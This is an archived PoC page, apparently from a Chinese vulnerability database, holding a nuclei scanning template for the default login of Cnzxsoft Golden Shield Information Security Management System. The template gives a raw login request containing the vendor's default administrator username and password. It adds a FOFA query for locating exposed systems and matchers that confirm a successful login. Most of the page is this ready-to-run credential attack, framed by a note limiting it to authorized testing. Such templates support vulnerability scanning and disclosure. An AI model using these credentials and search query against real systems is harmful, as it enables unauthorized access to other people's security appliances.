---
title: 'cnzxsoft-default-login: Cnzxsoft System - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Cnzxsoft System
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/others/cnzxsoft-default-login.yaml
biupoc_url: https://poc.biu.life/ti/NiLa8ap8cqfUTnPJ2w468Mg-YKc_cVBra-YSrUF8tprX-uD-959wKY_kJ44uTrOGQveMSbnrcwvw-c0uJ2ggPvZcVfM
references:
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://mygit.osfipin.com/release/121573780
- https://github.com/emadshanab/goby-poc/blob/main/cnzxsoft-information-security-management-system-default-account.json
- https://github.com/emadshanab/Goby-POC4/blob/main/ZhongXinJingDun_Default_administrator_password.json
- https://github.com/emadshanab/goby-poc1/blob/goby-poc/ZhongXinJingDun_Information_Security_Management_System_Default_Login.json
---

# cnzxsoft-default-login: Cnzxsoft System - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/NiLa8ap8cqfUTnPJ2w468Mg-YKc_cVBra-YSrUF8tprX-uD-959wKY_kJ44uTrOGQveMSbnrcwvw-c0uJ2ggPvZcVfM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Cnzxsoft System
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Cnzxsoft Golden Shield Information Security Management System has a default weak password.

## PoC

```yaml
id: cnzxsoft-default-login

info:
  name: Cnzxsoft System - Default Login
  author: SleepingBag945
  severity: high
  description: |
    Cnzxsoft Golden Shield Information Security Management System has a default weak password.
  metadata:
    verified: true
    max-request: 1
    fofa-query: 'title=="中新金盾信息安全管理系统"'
  tags: default-login,cnzxsoft,vuln

http:
  - raw:
      - |
        POST /?q=common/login  HTTP/1.1
        Host: {{Hostname}}
        Cookie: check_code=ptbh
        Content-Type: application/x-www-form-urlencoded

        name={{username}}&password={{password}}&checkcode=ptbh&doLoginSubmit=1

    payloads:
      username:
        - 'admin'
      password:
        - 'zxsoft1234!@#$'
    attack: pitchfork
    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(body,"1") && contains(header,"ZXSOFT_JDIS_USR_NAME=deleted") && !contains(body_1,"userpwd_error")'
        condition: and
# digest: 4a0a00473045022010784025d84e39467a76569e97f6fca7410c1f8b6abb427f29d906bdbc213c55022100a080d36c678fd620cb2bebe89ad9cac287fe025646e5d13c76836d8176a6ae1b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cnzxsoft-default-login-cnzxsoft-system-default-login.yaml`](../../pocs/2025/2025_cnzxsoft-default-login-cnzxsoft-system-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/others/cnzxsoft-default-login.yaml
- https://github.com/SleepingBag945/dddd/releases
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://mygit.osfipin.com/release/121573780
- https://github.com/emadshanab/goby-poc/blob/main/cnzxsoft-information-security-management-system-default-account.json
- https://github.com/emadshanab/Goby-POC4/blob/main/ZhongXinJingDun_Default_administrator_password.json
- https://github.com/emadshanab/goby-poc1/blob/goby-poc/ZhongXinJingDun_Information_Security_Management_System_Default_Login.json
